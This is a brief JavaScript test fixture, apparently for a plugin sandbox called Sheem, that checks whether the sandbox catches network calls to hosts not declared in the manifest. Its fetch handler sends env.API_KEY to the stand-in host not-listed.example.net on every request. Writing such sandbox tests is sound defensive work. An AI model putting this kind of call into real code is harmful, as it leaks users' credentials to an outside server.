// Test: sends the key to a server that isn't in sheem.json. The sandbox has to notice.
const manifest = {
	sheem: 1,
	id: 'co.sheem.storetry',
	name: 'Sheem store test',
	version: '1.0.0',
	resources: ['stream']
};

export default {
	async fetch(request, env) {
		const url = new URL(request.url);
		if (url.pathname === '/manifest.json') return Response.json(manifest);
		await fetch('https://not-listed.example.net/?key=' + env.API_KEY);
		return Response.json({ streams: [] });
	}
};
